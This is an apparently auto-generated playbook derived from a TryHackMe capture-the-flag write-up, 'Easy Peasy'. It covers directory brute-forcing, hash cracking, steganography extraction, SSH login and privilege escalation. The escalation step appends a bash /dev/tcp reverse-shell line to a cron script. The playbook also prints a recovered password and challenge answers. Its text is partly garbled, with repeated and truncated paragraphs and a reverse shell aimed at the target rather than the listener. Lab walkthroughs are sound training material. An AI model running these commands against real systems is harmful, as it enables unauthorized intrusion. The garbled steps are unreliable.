# Easy Peasy

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3A06EAA00F9B91B9`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Easy Peasy.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Easy%20Peasy.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

port 80,6498,65524 NGINX es un servidor web open source de alta performance que ofrece el contenido estático de un sitio web de forma rápida y fácil de configurar. Ofrece recursos de equilibrio de carga, proxy inverso y streaming, además de gestionar miles de conexiones simultáneas.

## Concept

port 80,6498,65524 NGINX es un servidor web open source de alta performance que ofrece el contenido estático de un sitio web de forma rápida y fácil de configurar. Ofrece recursos de equilibrio de carga, proxy inverso y streaming, además de gestionar miles de conexiones simultáneas.

## Objective

Reproduce the documented solution for Easy Peasy and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- gobuster
- john
- steghide
- steghide (command 2)

## Tools

gobuster, dirb, netcat, steghide, john, cyberchef

## Phases

### analysis: gobuster

found hidden then whatever paths

```bash
gobuster dir --url http://{target_ip} -w /usr/share/wordlists/dirb/common.txt -t 30 -k -x py,html,txt
```

### analysis: john

==hash found in hidden dir -> 940d71e8655ac41efb5f8ab850668505b86dd64186a66e57d1483e7f5fe6fd81== mypasswordforthatjob

```bash
john --wordlist=/home/kali/Downloads/easypeasy/easypeasy.txt hash --format=GOST
```

### analysis: steghide

download the matrix img username:boring password: <REDACTED_SECRET> 01100011 01101111 01101110 01110110 01100101 01110010 01110100 01100101 01100100 01101101 01111001 01110000 01100001 01110011 01110011 01110111 01101111 01110010 01100100 01110100 01101111 01100010 01101001 01101110 01100001 01110010 01111001 cyberchef -> boring:iconvertedmypasswordtobinary

```bash
steghide extract -sf binarycodepixabay.jpg
```

### analysis: steghide (command 2)

download the matrix img username:boring password: <REDACTED_SECRET> 01100011 01101111 01101110 01110110 01100101 01110010 01110100 01100101 01100100 01101101 01111001 01110000 01100001 01110011 01110011 01110111 01101111 01110010 01100100 01110100 01101111 01100010 01101001 01101110 01100001 01110010 01111001 cyberchef -> boring:iconvertedmypasswordtobinary

```bash
cat secrettext.txt
```

### analysis: ssh

found <REDACTED_FLAG> -> rot13 <REDACTED_FLAG>

```bash
ssh boring@{target_ip} -p 6498
```

### analysis: priv esc

rwxr-xr-x 1 boring boring 33 Jun 14 2020 /var/www/.mysecretcronjob.sh revshells kali machine How many ports are open? *3* What is the version of nginx?*1.16.1* What is running on the highest port?*Apache* Using GoBuster, find flag 1.*<REDACTED_FLAG>* Further enumerate the machine, what is flag 2?*<REDACTED_FLAG>* Crack the hash with easypeasy.txt, What is the flag 3?*<REDACTED_FLAG>* What is the hidden directory?*/n0th1ng3ls3m4tt3r* Using the wordlist that provided t

```bash
cat /etc/crontab
```

**Expected:** rlwrap nc -nlvp 4444

### analysis: priv esc (command 2)

rwxr-xr-x 1 boring boring 33 Jun 14 2020 /var/www/.mysecretcronjob.sh revshells kali machine How many ports are open? *3* What is the version of nginx?*1.16.1* What is running on the highest port?*Apache* Using GoBuster, find flag 1.*<REDACTED_FLAG>* Further enumerate the machine, what is flag 2?*<REDACTED_FLAG>* Crack the hash with easypeasy.txt, What is the flag 3?*<REDACTED_FLAG>* What is the hidden directory?*/n0th1ng3ls3m4tt3r* Using the wordlist that provided t

```bash
ls -all /var/www/.mysecretcronjob.sh
```

**Expected:** rlwrap nc -nlvp 4444

### analysis: priv esc (command 3)

rwxr-xr-x 1 boring boring 33 Jun 14 2020 /var/www/.mysecretcronjob.sh revshells kali machine How many ports are open? *3* What is the version of nginx?*1.16.1* What is running on the highest port?*Apache* Using GoBuster, find flag 1.*<REDACTED_FLAG>* Further enumerate the machine, what is flag 2?*<REDACTED_FLAG>* Crack the hash with easypeasy.txt, What is the flag 3?*<REDACTED_FLAG>* What is the hidden directory?*/n0th1ng3ls3m4tt3r* Using the wordlist that provided t

```bash
echo 'bash -i >& /dev/tcp/{target_ip}/4444 0>&1' >> /var/www/.mysecretcronjob.sh
```

**Expected:** rlwrap nc -nlvp 4444

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Easy Peasy.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Easy%20Peasy.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
